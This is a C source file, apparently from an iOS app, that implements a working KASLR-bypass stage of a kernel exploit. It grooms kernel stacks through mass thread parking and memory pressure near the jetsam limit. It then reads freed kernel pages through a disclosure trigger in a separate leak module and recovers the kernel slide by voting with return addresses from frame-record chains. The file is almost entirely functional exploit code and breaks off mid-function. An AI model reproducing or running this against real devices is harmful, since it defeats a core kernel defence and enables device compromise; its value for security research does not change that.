/* Freed-page KASLR resolver by @ecc521 (https://x.com/ecc521).
 *
 * kaslr_slide: recover the kernel's KASLR slide from the pages the trigger
 * in leak.c returns, as the user running it. iOS only; the app builds this
 * file with -Dmain=kslide_main.
 *
 * Every address that follows a call instruction in __TEXT_EXEC of the
 * kernelcache the app bundles (KSLIDE_KC) is a static candidate return
 * address. Kernel stacks are the only kernel memory that reaches the free page
 * list unzeroed with return addresses in it (zone elements are zeroed on
 * free): threads park in a pipe read so each holds its stack, are released
 * together, and stack_collect() hands the freed stacks to the free page list
 * at its next 5 s tick, while memory is held so the pageout scan that runs it
 * keeps running. Each leaked 16 KiB page is searched for an AArch64
 * frame-record chain, and each saved return address in one votes for
 * (address - candidate). The slide they agree on is the answer.
 *
 * Exit 0 with the slide, 1 if none was found within the time budget.
 */
#define _DARWIN_C_SOURCE
#include <compression.h>
#include <errno.h>
#include <fcntl.h>
#include <mach-o/loader.h>
#include <mach/mach.h>
#include <os/proc.h>
#include <pthread.h>
#include <stdarg.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/mman.h>
#include <sys/param.h>
#include <sys/stat.h>
#include <sys/sysctl.h>
#include <sys/time.h>
#include <unistd.h>

#include "kaslr_log.h"
#include "kaslr_slide.h"
#include "leak.h"

static KSLideLogCallback g_log_callback;
static void *g_log_context;
static KSLideResult g_result;
static char g_reason[160] = "not run";
static int g_trigger_unavailable;

int kslide_logf(int isError, const char *format, ...)
{
	char line[1024];
	va_list ap;
	va_start(ap, format);
	int length = vsnprintf(line, sizeof line, format, ap);
	va_end(ap);
	FILE *stream = isError ? stderr : stdout;
	(void)fputs(line, stream);
	(void)fflush(stream);
	if (g_log_callback)
		g_log_callback(g_log_context, line);
	return length;
}

void kslide_log_perror(const char *label)
{
	kslide_logf(1, "%s: %s\n", label, strerror(errno));
}

#define printf(...) kslide_logf(0, __VA_ARGS__)
#define fprintf(stream, ...) kslide_logf((stream) == stderr, __VA_ARGS__)
#define perror(label) kslide_log_perror(label)

#define KPAGE       16384u        /* hw.pagesize and kern.stack_size both */
#define KVA_MASK    0xFFFFFF0000000000ull
/* Kernel stacks sit in the same top-24-bit band as the kernelcache (0xffffff
 * on iOS). Set from com.apple.kernel's address. */
static uint64_t KVA_BAND = 0xFFFFFF0000000000ull;
#define MIN_VOTES   12            /* the vote refuses below this, or under 2x the runner-up */

static volatile int g_stop;

static double now(void)
{
	struct timeval tv;
	gettimeofday(&tv, NULL);
	return (double)tv.tv_sec + (double)tv.tv_usec / 1e6;
}

static unsigned sysctl_u32(const char *n)
{
	unsigned v = 0;
	size_t l = sizeof v;
	return sysctlbyname(n, &v, &l, NULL, 0) ? 0 : v;
}

/* --------------------------------------------------- the candidate set */

static const unsigned char *kc;
static size_t kc_len, kc_map_len;
static unsigned char *kc_map;
static uint64_t te_vmaddr, te_size, te_fileoff, kern_base;
static char kc_path[PATH_MAX], kc_uuid[40];

/* Set when no kernelcache for the running build could be loaded. The app then
 * reads freed pages without the slide instead of stopping. */
int kslide_kc_unusable;

static void kc_release(void)
{
	if (kc_map)
		munmap(kc_map, kc_map_len);
	kc = kc_map = NULL;
	kc_len = kc_map_len = 0;
	te_vmaddr = te_size = te_fileoff = kern_base = 0;
	kc_uuid[0] = 0;
}

/* The UUID taken is com.apple.kernel's own LC_UUID, which is what kern.uuid
 * reports; the collection's top-level LC_UUID never matches it. */
static int kc_try(const char *path)
{
	struct stat st;
	int fd = open(path, O_RDONLY);
	kc_release();
	if (fd < 0)
		return -1;
	if (fstat(fd, &st) || st.st_size < (off_t)sizeof(struct mach_header_64)) {
		close(fd);
		return -1;
	}
	unsigned char *raw = mmap(NULL, (size_t)st.st_size, PROT_READ, MAP_PRIVATE, fd, 0);
	close(fd);
	if (raw == MAP_FAILED)
		return -1;

	/* IMG4 wrapper around an LZFSE payload; world readable. */
	size_t off = 0;
	uint32_t magic = 0;
	if ((size_t)st.st_size >= 4)
		memcpy(&magic, raw, 4);
	for (size_t i = 0; magic != MH_MAGIC_64 && i + 4 < (size_t)st.st_size && i < 4096; i++)
		if (!memcmp(raw + i, "bvx", 3)) {
			off = i;
			break;
		}
	if (off) {
		size_t cap = 512u << 20;
		unsigned char *dst = mmap(NULL, cap, PROT_READ | PROT_WRITE,
					  MAP_PRIVATE | MAP_ANON, -1, 0);
		if (dst == MAP_FAILED) {
			munmap(raw, (size_t)st.st_size);
			return -1;
		}
		size_t n = compression_decode_buffer(dst, cap, raw + off,
						     (size_t)st.st_size - off, NULL,
						     COMPRESSION_LZFSE);
		munmap(raw, (size_t)st.st_size);
		if (!n) {
			munmap(dst, cap);
			return -1;
		}
		kc = kc_map = dst;
		kc_len = n;
		kc_map_len = cap;
	} else {
		kc = kc_map = raw;
		kc_len = kc_map_len = (size_t)st.st_size;
	}

	if (kc_len < sizeof(struct mach_header_64)) {
		kc_release();
		return -1;
	}
	const struct mach_header_64 *mh = (const void *)kc;
	if (mh->magic != MH_MAGIC_64 ||
	    mh->sizeofcmds > kc_len - sizeof *mh) {
		kc_release();
		return -1;
	}
	const unsigned char *p = kc + sizeof *mh;
	const unsigned char *commands_end = p + mh->sizeofcmds;
	for (uint32_t i = 0; i < mh->ncmds; i++) {
		if ((size_t)(commands_end - p) < sizeof(struct load_command)) {
			kc_release();
			return -1;
		}
		const struct load_command *lc = (const void *)p;
		if (lc->cmdsize < sizeof *lc ||
		    lc->cmdsize > (size_t)(commands_end - p)) {
			kc_release();
			return -1;
		}
		if (lc->cmd == LC_SEGMENT_64 &&
		    lc->cmdsize >= sizeof(struct segment_command_64)) {
			const struct segment_command_64 *sg = (const void *)p;
			if (!strcmp(sg->segname, "__TEXT_EXEC")) {
				te_vmaddr = sg->vmaddr;
				te_size = sg->vmsize;
				te_fileoff = sg->fileoff;
			}
		}
		/* LC_FILESET_ENTRY. The whole cache loads with one slide, so
		 * com.apple.kernel's header address plus the slide is the load
		 * address a debugger attached from outside prints. */
		if (lc->cmd == 0x80000035u && lc->cmdsize >= 32) {
			uint32_t eidoff;
			memcpy(&eidoff, p + 24, 4);
			if (eidoff < lc->cmdsize &&
			    memchr(p + eidoff, '\0', lc->cmdsize - eidoff) &&
			    !strcmp((const char *)p + eidoff, "com.apple.kernel")) {
				uint64_t fo;
				memcpy(&kern_base, p + 8, 8);
				memcpy(&fo, p + 16, 8);
				if (fo <= kc_len - sizeof(struct mach_header_64)) {
					const struct mach_header_64 *em = (const void *)(kc + fo);
					if (em->magic != MH_MAGIC_64 ||
					    em->sizeofcmds > kc_len - (size_t)fo - sizeof *em) {
						kc_release();
						return -1;
					}
					const unsigned char *q = (const unsigned char *)em + sizeof *em;
					const unsigned char *embedded_end = q + em->sizeofcmds;
					for (uint32_t j = 0; j < em->ncmds; j++) {
						if ((size_t)(embedded_end - q) < sizeof(struct load_command)) {
							kc_release();
							return -1;
						}
						const struct load_command *el = (const void *)q;
						if (el->cmdsize < sizeof *el ||
						    el->cmdsize > (size_t)(embedded_end - q)) {
							kc_release();
							return -1;
						}
						if (el->cmd == LC_UUID && el->cmdsize >= 24) {
							const unsigned char *u = q + 8;
							snprintf(kc_uuid, sizeof kc_uuid,
								 "%02X%02X%02X%02X-%02X%02X-%02X%02X-"
								 "%02X%02X-%02X%02X%02X%02X%02X%02X",
								 u[0], u[1], u[2], u[3], u[4], u[5], u[6], u[7],
								 u[8], u[9], u[10], u[11], u[12], u[13], u[14], u[15]);
							break;
						}
						q += el->cmdsize;
					}
				}
			}
		}
		p += lc->cmdsize;
	}
	if (!te_vmaddr || !kern_base) {
		kc_release();
		return -1;
	}
	snprintf(kc_path, sizeof kc_path, "%s", path);
	return 0;
}

/* kern.uuid is unreadable from an iOS app, which used to skip the build check
 * and run against the wrong kernelcache. Then the kernel's own version string
 * (kern.version) must appear in the cache. Returns 1 if the cache is the
 * running kernel's. */
static int kc_is_running(const char *want_uuid)
{
	if (want_uuid[0])
		return !strcasecmp(kc_uuid, want_uuid);
	char ver[256];
	size_t vl = sizeof ver;
	if (sysctlbyname("kern.version", ver, &vl, NULL, 0) || vl < 16)
		return 0;
	return memmem(kc, kc_len, ver, strnlen(ver, sizeof ver)) != NULL;
}

/* An app cannot read the device's own kernelcache, so the app bundles the
 * public one for the build and names it in KSLIDE_KC. A candidate set built
 * from a kernel that is not running never agrees on anything, so the cache has
 * to be the running build's. */
static int kc_load(void)
{
	char want[64] = "";
	size_t wl = sizeof want;

	if (sysctlbyname("kern.uuid", want, &wl, NULL, 0))
		want[0] = 0;
	const char *named = getenv("KSLIDE_KC");
	if (!named) {
		fprintf(stderr, "KSLIDE_KC is not set: no kernelcache to build the "
			"candidate set from\n");
		return -1;
	}
	if (kc_try(named)) {
		fprintf(stderr, "cannot parse the kernelcache at %s\n", named);
		return -1;
	}
	if (!kc_is_running(want)) {
		fprintf(stderr, "%s carries com.apple.kernel %s, which is not the "
			"running kernel (kern.uuid %s): wrong build\n", named, kc_uuid,
			want[0] ? want : "unreadable, kern.version not found in it");
		kc_release();
		return -1;
	}
	return 0;
}

static int is_call(uint32_t insn)
{
	return (insn & 0xFC000000u) == 0x94000000u ||   /* BL imm26 */
	       (insn & 0xFFFFFC1Fu) == 0xD63F0000u ||   /* BLR Xn   */
	       (insn & 0xFFFFFC1Fu) == 0xD63F081Fu ||   /* BLRAAZ   */
	       (insn & 0xFFFFFC1Fu) == 0xD63F0C1Fu ||   /* BLRABZ   */
	       (insn & 0xFFFFFC00u) == 0xD73F0800u ||   /* BLRAA    */
	       (insn & 0xFFFFFC00u) == 0xD73F0C00u;     /* BLRAB    */
}

/* __TEXT_EXEC is far under 4 GiB, so a candidate is identified by its low 32
 * bits, and slides are 16 KiB aligned. Bucket candidates by their low 14 bits
 * so matching one disclosed word costs one bucket walk. */
#define SLIDE_ALIGN 0x4000u
#define NSLIDES     (1u << 18)
static uint32_t *ra_flat, *ra_off;
static size_t ra_n;

static int ra_build(void)
{
	if (te_fileoff >= kc_len)
		return -1;
	uint64_t available = kc_len - (size_t)te_fileoff;
	uint64_t scan_size = te_size < available ? te_size : available;
	if (scan_size < 4 || scan_size / 4 > SIZE_MAX / sizeof(uint32_t))
		return -1;
	size_t n = (size_t)(scan_size / 4);
	uint32_t *tmp = malloc(n * sizeof *tmp);
	uint32_t *cnt = calloc(SLIDE_ALIGN + 1, sizeof *cnt);
	uint32_t *cur = malloc((SLIDE_ALIGN + 1) * sizeof *cur);
	ra_off = malloc((SLIDE_ALIGN + 1) * sizeof *ra_off);
	if (!tmp || !cnt || !cur || !ra_off) {
		free(tmp);
		free(cnt);
		free(cur);
		free(ra_off);
		ra_off = NULL;
		return -1;
	}

	const unsigned char *base = kc + te_fileoff;
	size_t k = 0;
	for (size_t i = 0; i < n; i++) {
		uint32_t insn;
		memcpy(&insn, base + i * 4, 4);
		if (is_call(insn))
			tmp[k++] = (uint32_t)(te_vmaddr + i * 4 + 4);
	}
	for (size_t i = 0; i < k; i++)
		cnt[tmp[i] & (SLIDE_ALIGN - 1)]++;
	uint32_t acc = 0;
	for (uint32_t b = 0; b < SLIDE_ALIGN; b++) {
		ra_off[b] = acc;
		acc += cnt[b];
	}
	ra_off[SLIDE_ALIGN] = acc;
	ra_flat = malloc((size_t)(acc ? acc : 1) * sizeof *ra_flat);
	if (!ra_flat) {
		free(tmp);
		free(cnt);
		free(cur);
		free(ra_off);
		ra_off = NULL;
		return -1;
	}
	memcpy(cur, ra_off, (SLIDE_ALIGN + 1) * sizeof *cur);
	for (size_t i = 0; i < k; i++)
		ra_flat[cur[tmp[i] & (SLIDE_ALIGN - 1)]++] = tmp[i];
	free(tmp);
	free(cnt);
	free(cur);
	ra_n = k;
	return k == 0 ? -1 : 0;
}

/* --------------------------------------------------------------- groom */

/* Threads asleep in a pipe read hold their kernel stacks (msleep keeps the
 * stack). Closing the write end wakes them all, so PARK stacks go back to the
 * stack free list at once, and stack_collect() hands what exceeds its target
 * to the VM free page list at the next 5 s stack tick.
 *
 * The pool waits on a Mach semaphore between parks, which blocks with a
 * continuation and holds no stack. A park therefore holds PARK stacks only
 * from the first semaphore_signal() to the close, ~13 ms for PARK on 4 cores.
 * A tick inside that window adds PARK to the collection target, which then
 * takes ~20 s to decay, so the window is kept as short as it can be. */
#define PARK 800
#define PARK_POOL 1900   /* kern.num_taskthreads is 2048 */
static semaphore_t park_gate;
static volatile int park_rfd = -1, parked, unparked, park_made;
static volatile int park_stop;
static pthread_t park_threads[PARK_POOL];

static void *park_thread(void *v)
{
	(void)v;
	char c;
	for (;;) {
		if (semaphore_wait(park_gate) != KERN_SUCCESS)
			return NULL;
		if (park_stop)
			return NULL;
		__sync_fetch_and_add(&parked, 1);
		(void)!read(park_rfd, &c, 1);
		__sync_fetch_and_add(&unparked, 1);
	}
}

/* Grow the pool to n threads. It starts at PARK and grows only when a park
 * is not enough, because at exit every pool thread needs a stack again to
 * terminate, and that is a window like a park's. */
static int park_grow(int n)
{
	pthread_attr_t attr;
	if (!park_gate &&
	    semaphore_create(mach_task_self(), &park_gate, SYNC_POLICY_FIFO, 0))
		return -1;
	if (n > PARK_POOL)
		n = PARK_POOL;
	if (park_made >= n)
		return 0;
	park_stop = 0;
	pthread_attr_init(&attr);
	pthread_attr_setstacksize(&attr, 16 * 1024);
	while (park_made < n &&
	       !pthread_create(&park_threads[park_made], &attr, park_thread, NULL))
		park_made++;
	pthread_attr_destroy(&attr);
	usleep(20 * 1000);       /* let the new threads reach the gate */
	return park_made ? 0 : -1;
}

static void park_release(void)
{
	if (!park_gate)
		return;
	park_stop = 1;
	for (int i = 0; i < park_made; i++)
		semaphore_signal(park_gate);
	for (int i = 0; i < park_made; i++)
		pthread_join(park_threads[i], NULL);
	semaphore_destroy(mach_task_self(), park_gate);
	park_gate = MACH_PORT_NULL;
	park_made = 0;
	parked = unparked = 0;
	park_rfd = -1;
	park_stop = 0;
}

/* Park n stacks. Returns how long they were held, in seconds. */
static double kstack_park(int n)
{
	int fd[2];
	if (n > park_made)
		n = park_made;
	if (n <= 0 || pipe(fd))
		return 0;
	park_rfd = fd[0];
	parked = unparked = 0;
	double t = now();
	for (int i = 0; i < n; i++)
		semaphore_signal(park_gate);
	for (int i = 0; i < 2000 && parked < n; i++)
		usleep(100);
	usleep(2000);            /* the last ones from the counter into msleep */
	close(fd[1]);
	for (int i = 0; i < 2000 && unparked < parked; i++)
		usleep(100);
	double held = now() - t;
	close(fd[0]);
	return held;
}

/* stack_collect() runs from the pageout garbage collector, which runs only
 * while the pageout scan is active, which is only while free pages are under
 * vm.vm_page_free_target. Incompressible anonymous memory is held to keep them
 * there. An app cannot read the free count, but it can read its own headroom
 * before jetsam; filling to just under that limit is what pushes the device
 * into the pageout scan, since iOS already keeps little memory free.
 * squeeze_hold() runs every groom tick and keeps the hold at that edge. */
#define SQ_CHUNK (16u << 20)
#define SQ_APP_MARGIN (384ull << 20)
static void **sq;
static volatile int sq_n;
static int sq_cap;
static volatile int sustain_stop;
static pthread_t sustain_tid;
static int sustain_live;

/* Walking held memory that pageout has compressed pulls it back in, which
 * keeps free pages low without growing the footprint. */
static pthread_mutex_t sq_lock = PTHREAD_MUTEX_INITIALIZER;
static void *sustain_thread(void *v)
{
	(void)v;
	while (!sustain_stop) {
		for (int i = 0; i < sq_n && !sustain_stop; i++) {
			pthread_mutex_lock(&sq_lock);
			volatile uint64_t *q = i < sq_n ? sq[i] : NULL;
			uint64_t acc = 0;
			for (size_t j = 0; q && j < SQ_CHUNK / 8 && !sustain_stop; j += KPAGE / 8)
				acc += q[j];
			pthread_mutex_unlock(&sq_lock);
			(void)acc;
		}
		usleep(50 * 1000);
	}
	return NULL;
}

static void sq_fill(uint64_t *p, uint64_t x)
{
	size_t seed = (1u << 20) / 8;
	for (size_t i = 0; i < seed; i++) {
		x ^= x << 13;
		x ^= x >> 7;
		x ^= x << 17;
		p[i] = x;
	}
	for (size_t o = seed; o < SQ_CHUNK / 8; o += seed)
		memcpy(p + o, p, 1u << 20);
}

/* Returns the MB held. */
static size_t squeeze(void)
{
	size_t avail = os_proc_available_memory();
	if (!avail)
		return 0;
	sq_cap = (int)(avail / SQ_CHUNK) + 1;
	if (!(sq = calloc((size_t)sq_cap, sizeof *sq)))
		return 0;
	uint64_t x = 0x243F6A8885A308D3ull ^ (uint64_t)getpid();
	while (sq_n < sq_cap && os_proc_available_memory() > SQ_APP_MARGIN + SQ_CHUNK) {
		uint64_t *p = mmap(NULL, SQ_CHUNK, PROT_READ | PROT_WRITE,
				   MAP_PRIVATE | MAP_ANON, -1, 0);
		if (p == MAP_FAILED)
			break;
		sq_fill(p, x ^ (uint64_t)sq_n << 32);
		sq[sq_n++] = p;
	}
	sustain_stop = 0;
	sustain_live = !pthread_create(&sustain_tid, NULL, sustain_thread, NULL);
	return (size_t)sq_n * (SQ_CHUNK >> 20);
}

/* The controller: called every groom tick. Too little pressure and the pageout
 * scan stops, and with it the collection at the next tick; too much and jetsam
 * takes the app. */
static void squeeze_hold(void)
{
	if (!sq)
		return;
	size_t avail = os_proc_available_memory();
	if (avail < SQ_APP_MARGIN / 2 && sq_n > 0) {
		pthread_mutex_lock(&sq_lock);
		munmap(sq[--sq_n], SQ_CHUNK);
		sq[sq_n] = NULL;
		pthread_mutex_unlock(&sq_lock);
	} else if (avail > SQ_APP_MARGIN + SQ_CHUNK && sq_n < sq_cap) {
		uint64_t *p = mmap(NULL, SQ_CHUNK, PROT_READ | PROT_WRITE,
				   MAP_PRIVATE | MAP_ANON, -1, 0);
		if (p != MAP_FAILED) {
			sq_fill(p, 0x9E3779B97F4A7C15ull ^ (uint64_t)sq_n << 32);
			pthread_mutex_lock(&sq_lock);
			sq[sq_n++] = p;
			pthread_mutex_unlock(&sq_lock);
		}
	}
}

/* Joined, not detached: a release landing mid-walk would unmap memory the
 * sustain thread is reading. */
static void squeeze_release(void)
{
	sustain_stop = 1;
	if (sustain_live)
		pthread_join(sustain_tid, NULL);
	sustain_live = 0;
	for (int i = 0; i < sq_n; i++)
		munmap(sq[i], SQ_CHUNK);
	sq_n = 0;
	free(sq);
	sq = NULL;
	sq_cap = 0;
}

/* ----------------------------------------------------- recognize, vote */

#define SEEN_BITS 22
#define SEEN_SZ   (1u << SEEN_BITS)
static pthread_mutex_t g_lock = PTHREAD_MUTEX_INITIALIZER;
static uint32_t *votes, *seen;
static size_t nseen;
static uint64_t g_runs, g_pages, g_chainpages;
static int g_ticks, g_parks;

/* Votes are additive over distinct words, so each disclosed low-32 word is
 * counted once however often it comes back. */
static void vote(uint64_t w)
{
	uint32_t lo = (uint32_t)w;
	if (!lo)
		return;
	uint32_t i = (lo * 2654435761u) >> (32 - SEEN_BITS);
	for (;;) {
		if (!seen[i]) {
			if (nseen * 4 > SEEN_SZ * 3)
				return;
			seen[i] = lo;
			nseen++;
			break;
		}
		if (seen[i] == lo)
			return;
		i = (i + 1) & (SEEN_SZ - 1);
	}
	uint32_t b = lo & (SLIDE_ALIGN - 1);
	for (uint32_t j = ra_off[b]; j < ra_off[b + 1]; j++)
		votes[((lo - ra_flat[j]) / SLIDE_ALIGN) & (NSLIDES - 1)]++;
}

static void vote_top(uint32_t *best, uint32_t *v1, uint32_t *v2)
{
	uint32_t b = 0, a = 0, c = 0;
	for (uint32_t s = 1; s < NSLIDES; s++) {
		uint32_t v = votes[s];
		if (v > a) {
			c = a;
			a = v;
			b = s;
		} else if (v > c) {
			c = v;
		}
	}
	*best = b;
	*v1 = a;
	*v2 = c;
}

/* Find the longest frame-record chain in one kernel page and vote with each
 * saved return address on it. Saved x29 is not signed, which makes the chain
 * findable; the saved x30 beside it usually is, which is why the vote uses
 * the low 32 bits. Three links minimum. */
static void scan_page(const unsigned char *pg)
{
	const uint64_t *w = (const uint64_t *)(const void *)pg;
	int best_len = 0, best_off = -1;
	for (unsigned o = 0; o + 16 < KPAGE; o += 16) {
		uint64_t v = w[o / 8];
		if ((v & KVA_MASK) != KVA_BAND)
			continue;
		uint64_t base = v & ~(uint64_t)(KPAGE - 1);
		unsigned oo = o;
		int len = 0;
		while ((v & KVA_MASK) == KVA_BAND && (v & ~(uint64_t)(KPAGE - 1)) == base) {
			unsigned tgt = (unsigned)(v & (KPAGE - 1));
			if (tgt <= oo || (tgt & 15) || tgt + 8 >= KPAGE)
				break;
			len++;
			oo = tgt;
			v = w[tgt / 8];
		}
		if (len > best_len) {
			best_len = len;
			best_off = (int)o;
		}
	}
	if (best_len < 3)
		return;

	g_chainpages++;
	uint64_t v = w[best_off / 8];
	uint64_t base = v & ~(uint64_t)(KPAGE - 1);
	unsigned oo = (unsigned)best_off;
	for (;;) {
		if (oo + 8 < KPAGE)
			vote(w[(oo + 8) / 8]);
		if ((v & KVA_MASK) != KVA_BAND || (v & ~(uint64_t)(KPAGE - 1)) != base)
			break;
		unsigned tgt = (unsigned)(v & (KPAGE - 1));
		if (tgt <= oo || (tgt & 15) || tgt + 8 >= KPAGE)
			break;
		oo = tgt;
		v = w[tgt / 8];
	}
}

/* ------------------------------------------------------------- harvest */

/* Cut each trigger's buffer back into the kernel pages it came from, using
 * leak_kpage_off, and scan the ones holding bytes the target never held. */
static void *harvest(void *v)
{
	(void)v;
	unsigned char *buf = malloc(leak_cap);
	static unsigned char pg[KPAGE];
	if (!buf) {
		g_stop = 2;
		return NULL;
	}
	long missed = 0;
	while (!g_stop) {
		memset(buf, 0, leak_cap);
		ssize_t got = leak_once(buf);
		if (got == -2 || (got < 0 && ++missed > 100000)) {
			g_stop = 2;
			break;
		}
		if (got < 0)
			continue;
		missed = 0;
		size_t n = (size_t)got, k = leak_kpage_off % KPAGE;
		pthread_mutex_lock(&g_lock);
		g_runs++;
		for (size_t s = 0; s < n + k; s += KPAGE) {
			size_t lo = s > k ? s - k : 0, hi = s + KPAGE - k;
			if (hi > n)
				hi = n;
			int foreign = 0;
			for (size_t i = lo; i < hi && !foreign; i++)
				foreign = !leak_expected(buf, i);
			if (!foreign)
				continue;
			memset(pg, 0, KPAGE);
			memcpy(pg + (lo + k - s), buf + lo, hi - lo);
			g_pages++;
			scan_page(pg);
		}
		pthread_mutex_unlock(&g_lock);
	}
	free(buf);
	return NULL;
}

/* ---------------------------------------------------------------- main */

static int kslide_main(int argc, char **argv)
{
	double budget = 600;
	int a = 1;
	if (a + 1 < argc && !strcmp(argv[a], "-t")) {
		budget = atof(argv[a + 1]);
		a += 2;
	}
	if (a >= argc) {
		fprintf(stderr, "usage: %s [-t seconds] %s\n", argv[0], leak_usage);
		return 2;
	}
	unsigned kss = sysctl_u32("kern.stack_size");   /* 0: not readable here */
	if (sysctl_u32("hw.pagesize") != KPAGE || (kss && kss != KPAGE)) {
		fprintf(stderr, "this needs %u-byte pages and kernel stacks; this machine "
			"has %u and %u\n", KPAGE, sysctl_u32("hw.pagesize"),
			sysctl_u32("kern.stack_size"));
		return 2;
	}

	char ver[32] = "?", build[32] = "?";
	size_t l = sizeof ver;
	sysctlbyname("kern.osproductversion", ver, &l, NULL, 0);
	l = sizeof build;
	sysctlbyname("kern.osversion", build, &l, NULL, 0);
	setvbuf(stdout, NULL, _IOLBF, 0);
	printf("[*] iOS %s (%s), uid %d\n", ver, build, (int)getuid());

	kslide_kc_unusable = 0;
	if (kc_load() || ra_build()) {
		kslide_kc_unusable = 1;
		return 2;
	}
	KVA_BAND = kern_base & KVA_MASK;
	/* main can run more than once in a process (the app's Run button) */
	free(votes);
	free(seen);
	nseen = 0;
	g_stop = 0;
	g_runs = g_pages = g_chainpages = 0;
	g_ticks = g_parks = 0;
	votes = calloc(NSLIDES, sizeof *votes);
	seen = calloc(SEEN_SZ, sizeof *seen);
	if (!votes || !seen)
		return 2;
	printf("[*] kernelcache %s\n    com.apple.kernel %s (kern.uuid), %zu candidate "
	       "return addresses\n", kc_path, kc_uuid, ra_n);

	int rc = leak_setup(argc - a, argv + a);
	if (rc) {
		g_trigger_unavailable = 1;
		return rc;
	}

	double t0 = now();
	pthread_t h;
	if (pthread_create(&h, NULL, harvest, NULL)) {
		perror("pthread_create");
		leak_teardown();
		return 2;
	}
	/* Park before the squeeze: if nothing has run stack_collect() since the
	 * last 5 s stack tick, the pressure the squeeze creates runs it at once.
	 * Otherwise it runs at the next tick. */
	double lavg[3] = { 0 }, plavg[3] = { 0 }, repulse = 0, last_tick = now();
	uint64_t chains_at_tick = 0;
	int have_lavg = getloadavg(plavg, 3) == 3;
	printf("[*] tick source: %s\n", have_lavg ? "getloadavg" : "5 s timer (getloadavg refused)");
	g_parks = 1;
	if (park_grow(PARK))
		fprintf(stderr, "could not start the park threads\n");
	int park_n = PARK;
	double held_s = kstack_park(park_n);
	{
		uint64_t mem = 0;
		size_t ml = sizeof mem;
		sysctlbyname("hw.memsize", &mem, &ml, NULL, 0);
		printf("[*] memory: %llu MB RAM, %zu MB available to this app before jetsam\n",
		       (unsigned long long)(mem >> 20), os_proc_available_memory() >> 20);
	}
	size_t held = squeeze();
	printf("[*] groom: %.2fs: %d stacks parked for %.0f ms, %zu MB held\n",
	       now() - t0, park_n, held_s * 1000, held);

	double last = t0, elapsed = 0;
	uint32_t best = 0, v1 = 0, v2 = 0;
	int fired = 0;
	while (!fired && g_stop != 2 && elapsed < budget) {
		/* The load average and the stack tick are recomputed together
		 * every 5 s, so a change in it marks a tick. With no load
		 * average, assume a tick every 5 s after the last one. */
		int tick;
		if (have_lavg) {
			getloadavg(lavg, 3);
			tick = memcmp(lavg, plavg, sizeof lavg) != 0;
		} else {
			tick = now() - last_tick >= 5.0;
		}
		if (tick) {
			memcpy(plavg, lavg, sizeof lavg);
			last_tick = now();
			g_ticks++;
			repulse = now() + 1.5;
			chains_at_tick = g_chainpages;
		}
		/* Re-park only when a tick came and went without stacks, and 1.5 s
		 * after it: then the collection has run, and the park's
		 * allocations and frees land well inside one period. */
		if (repulse && now() >= repulse) {
			repulse = 0;
			/* Someone else's churn can hold the collection target above
			 * one park; a bigger park still clears it. */
			if (g_chainpages == chains_at_tick) {
				park_n = park_n * 2 > PARK_POOL ? PARK_POOL : park_n * 2;
				park_grow(park_n);
				kstack_park(park_n);
				g_parks++;
			}
		}
		squeeze_hold();
		usleep(50 * 1000);
		pthread_mutex_lock(&g_lock);
		vote_top(&best, &v1, &v2);
		uint64_t runs = g_runs, pages = g_pages, cp = g_chainpages;
		pthread_mutex_unlock(&g_lock);
		elapsed = now() - t0;
		fired = v1 >= MIN_VOTES && v1 >= 2 * v2;
		if (fired || now() - last >= 2) {
			printf("    %6.1fs  %llu %ss  %llu pages  %llu with a frame chain  "
			       "best 0x%llx, %u votes to %u  (%d ticks, %d parks)\n", elapsed,
			       (unsigned long long)runs, leak_unit, (unsigned long long)pages,
			       (unsigned long long)cp, (unsigned long long)best * SLIDE_ALIGN,
			       v1, v2, g_ticks, g_parks);
			last = now();
		}
	}
	int failed = g_stop == 2;
	g_stop = 1;
	pthread_join(h, NULL);
	leak_teardown();
	squeeze_release();
	if (failed) {
		g_trigger_unavailable = 1;
		fprintf(stderr, "the trigger stopped working; see above\n");
		return 2;
	}
	if (!fired) {
		printf("\n[-] no slide after %.0f s: %llu pages, %llu with a frame chain, "
		       "best %u votes to %u\n", elapsed, (unsigned long long)g_pages,
		       (unsigned long long)g_chainpages, v1, v2);
		return 1;
	}
	uint64_t slide = (uint64_t)best * SLIDE_ALIGN;
	g_result.slide = slide;
	g_result.staticKernelBase = kern_base;
	g_result.runtimeKernelBase = kern_base + slide;
	printf("\n[+] KASLR slide          0x%llx\n", (unsigned long long)slide);
	printf("    kernel load address  0x%llx (com.apple.kernel)\n",
	       (unsigned long long)(kern_base + slide));
	return 0;
}

static void resolver_release(void)
{
	squeeze_release();
	park_release();
	leak_teardown();
	kc_release();
	free(ra_flat);
	ra_flat = NULL;
	free(ra_off);
	ra_off = NULL;
	ra_n = 0;
	free(votes);
	votes = NULL;
	free(seen);
	seen = NULL;
	nseen = 0;
}

KSLideStatus kslide_resolve(const char *kernelcachePath,
                            const char *writableDirectory,
                            unsigned timeoutSeconds,
                            KSLideLogCallback callback,
                            void *callbackContext,
                            KSLideResult *result)
{
	memset(&g_result, 0, sizeof g_result);
	g_trigger_unavailable = 0;
	kslide_kc_unusable = 0;
	g_log_callback = callback;
	g_log_context = callbackContext;
	snprintf(g_reason, sizeof g_reason, "%s", "resolver did not complete");

	if (!kernelcachePath || !*kernelcachePath ||
	    !writableDirectory || !*writableDirectory || !result) {
		snprintf(g_reason, sizeof g_reason, "%s", "invalid resolver arguments");
		g_log_callback = NULL;
		g_log_context = NULL;
		return KSLideStatusError;
	}
	if (timeoutSeconds == 0)
		timeoutSeconds = 60;
	if (timeoutSeconds > 600)
		timeoutSeconds = 600;
	if (setenv("KSLIDE_KC", kernelcachePath, 1) != 0) {
		snprintf(g_reason, sizeof g_reason, "cannot select kernelcache: %s",
		         strerror(errno));
		g_log_callback = NULL;
		g_log_context = NULL;
		return KSLideStatusError;
	}

	char seconds[16];
	snprintf(seconds, sizeof seconds, "%u", timeoutSeconds);
	char *argv[] = { "terminus-kaslr", "-t", seconds,
	                 (char *)writableDirectory, NULL };
	int rc = kslide_main(4, argv);
	KSLideStatus status;
	if (rc == 0) {
		*result = g_result;
		snprintf(g_reason, sizeof g_reason, "%s", "slide recovered");
		status = KSLideStatusPass;
	} else if (kslide_kc_unusable) {
		snprintf(g_reason, sizeof g_reason, "%s",
		         "kernelcache is missing, malformed, or not the running build");
		status = KSLideStatusKernelcacheUnavailable;
	} else if (g_trigger_unavailable) {
		snprintf(g_reason, sizeof g_reason, "%s",
		         "freed-page disclosure stopped returning pages");
		status = KSLideStatusTriggerUnavailable;
	} else if (rc == 1) {
		snprintf(g_reason, sizeof g_reason, "%s",
		         "no unambiguous slide within the time budget");
